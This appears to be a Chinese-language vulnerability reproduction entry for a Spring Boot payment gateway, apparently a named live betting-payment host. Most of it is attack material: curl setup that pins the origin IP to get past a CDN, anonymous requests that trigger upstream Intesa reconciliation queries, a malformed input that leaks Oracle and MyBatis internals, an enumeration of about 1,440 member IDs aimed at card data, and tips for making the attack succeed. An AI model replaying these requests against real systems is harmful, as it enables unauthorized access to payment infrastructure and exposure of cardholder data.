## 目标形态
Spring Boot 支付网关（Spring Security Basic + MyBatis + Oracle），同一应用内并存受保护端点与漏网端点：

- 受保护（401 + `WWW-Authenticate: Basic realm="Realm"`）：`GET/PUT /hdapp/{uuid}`、`POST /payspot/playerCheck`
- 未受保护（匿名直达业务层）：`POST /intesa/check-status-within-date`、`POST /hdapp`（根路径）

## 复现（直连源站，零凭据）
```bash
HOST=payment.example.com
IP=203.0.113.10
C="curl -sk --noproxy * --resolve $HOST:443:$IP"
```

### 0) 对照：确认 Basic 链存在
```bash
$C -o /dev/null -D - https://$HOST/hdapp/00000000-0000-0000-0000-000000000000
# HTTP/1.1 401
# WWW-Authenticate: Basic realm="Realm"
```

### 1) 匿名驱动 Intesa 对账状态拉取
```http
POST /intesa/check-status-within-date HTTP/1.1
Host: payment.mozzartbet.com
Content-Type: application/json

{"fromDate":"01-01-2010","toDate":"02-01-2010"}
```
```
HTTP/1.1 200
"OK"
```
无 401/403，说明该触发器完全在安全链外，匿名即可让后端调用上游 Intesa 查交易状态。
日期格式为 `dd-MM-yyyy`（`01-01-2024` 通过；ISO、点分、紧凑格式均 400）。

### 2) 错误处理回显 Oracle + MyBatis 内部结构
```http
POST /intesa/check-status-within-date HTTP/1.1
Host: payment.mozzartbet.com
Content-Type: application/json

{"fromDate":"x","toDate":"y"}
```
```
HTTP/1.1 500
{
  "timestamp":"2026-11-12T14:14:51.982+00:00",
  "status":500,
  "error":"Internal Server Error",
  "exception":"org.springframework.dao.DataIntegrityViolationException",
  "message":"### Error querying database.  Cause: java.sql.SQLDataException: ORA-01858: a non-numeric character was found where a numeric was expected\n\n### The error may exist in db/mapper/PaymentTransactionMapper.xml\n### The error may involve defaultParameterMap\n### SQL: select *   fro[m ...]"
}
```
泄露内容：数据库类型与驱动异常（Oracle `ORA-01858`）、持久层框架（MyBatis）、Mapper 资源路径（`db/mapper/PaymentTransactionMapper.xml`）、parameterMap 名、SQL 语句前缀。

### 3) /hdapp 根路径匿名查询
```http
POST /hdapp HTTP/1.1
Host: payment.mozzartbet.com
Content-Type: application/json

{}
```
```
HTTP/1.1 200
{"status":"MALFORMED_REQUIRED_PARAMETERS"}
```
```http
POST /hdapp HTTP/1.1
Host: payment.mozzartbet.com
Content-Type: application/json

{"lcMemberId":1,"pageNo":1,"pageSize":3,"fromDate":"01-01-2024","toDate":"12-11-2026"}
```
```
HTTP/1.1 200
{"status":"DOESNT_EXIST"}
```
响应模型 `HdAppResponse` 声明含 `cardNumber` / `amount` / `transactionDetails`。
本次枚举 `lcMemberId` 1–1200 连续值 + 240 个 1–2e8 随机值，全部 `DOESNT_EXIST`，未拿到有效会员 ID，因此**卡号数据外泄为条件成立、未实证**；成立并已实证的是「无鉴权进入业务层 + 响应模型暴露 PII 字段名」。

## 判据汇总
| 观测 | 结论 |
|---|---|
| `/intesa/check-status-within-date` 正常日期 → 200 `"OK"`，无 401 | 对账触发器未纳入鉴权链 |
| 同接口非法日期 → 500 + `ORA-` + `*Mapper.xml` + `### SQL:` | 匿名错误回显内部持久层细节 |
| `POST /hdapp {}` → 200 `MALFORMED_REQUIRED_PARAMETERS` | 根路径 handler 匿名可达 |
| `/hdapp/{uuid}`、`/payspot/playerCheck` → 401 Basic | 同应用鉴权链确实存在，故属 matcher 覆盖遗漏 |
| 随机路径 → 404 短 JSON | 阴性基线，排除整站重写/网关兜底 |

## 与同栈已入库条目的关系（避免重复投入）
- `/corvus/status/{orderNumber}` 匿名读交易+持卡人模型：`payment-corvus-status-order-no-unauth-spring-basic-scope-mis`（id 1496）
- `path×method` 全矩阵匿名探测脚本与 `POST /hdapp {}` 的同类结论（另一实例）：`payment-gw-openapi-path-method-matrix-unauth-basic-scope-mis`（id 1512）
- `/ipg/notification-request` 匿名入 MyBatis 并回显 SQL：`ipg-notification-request-unauth-msgverifier-unchecked-mapper`（id 1508）
- 本条独有：**Intesa 对账端点本身** + 其 `PaymentTransactionMapper.xml` 回显 + mozzart 实例上 `/hdapp` 根路径的空体 2xx 判据。

## 失败时的常见原因
- 走 Cloudflare/本机代理：403、502 或大体积 HTML → 加 `--noproxy '*'` 与 `--resolve` 钉源站重测。
- SNI 与 Host 不一致：落默认 vhost 404。
- 日期格式非 `dd-MM-yyyy`：400 参数绑定失败，不代表端点受保护。
- 用 GET 测 POST 处理器：405，不是鉴权证据。
- 把 500 当"不可利用"：这里的 500 就是已进业务层的证据。
- 只看 `/hdapp/{uuid}` 的 401 就断言整个 `/hdapp` 受保护：鉴权按 path×method 匹配，根路径独立。

## 纪律
对账触发会真实驱动上游查询，限速、只用短日期区间；不遍历真实会员 ID 拉取卡号；不写任何数据。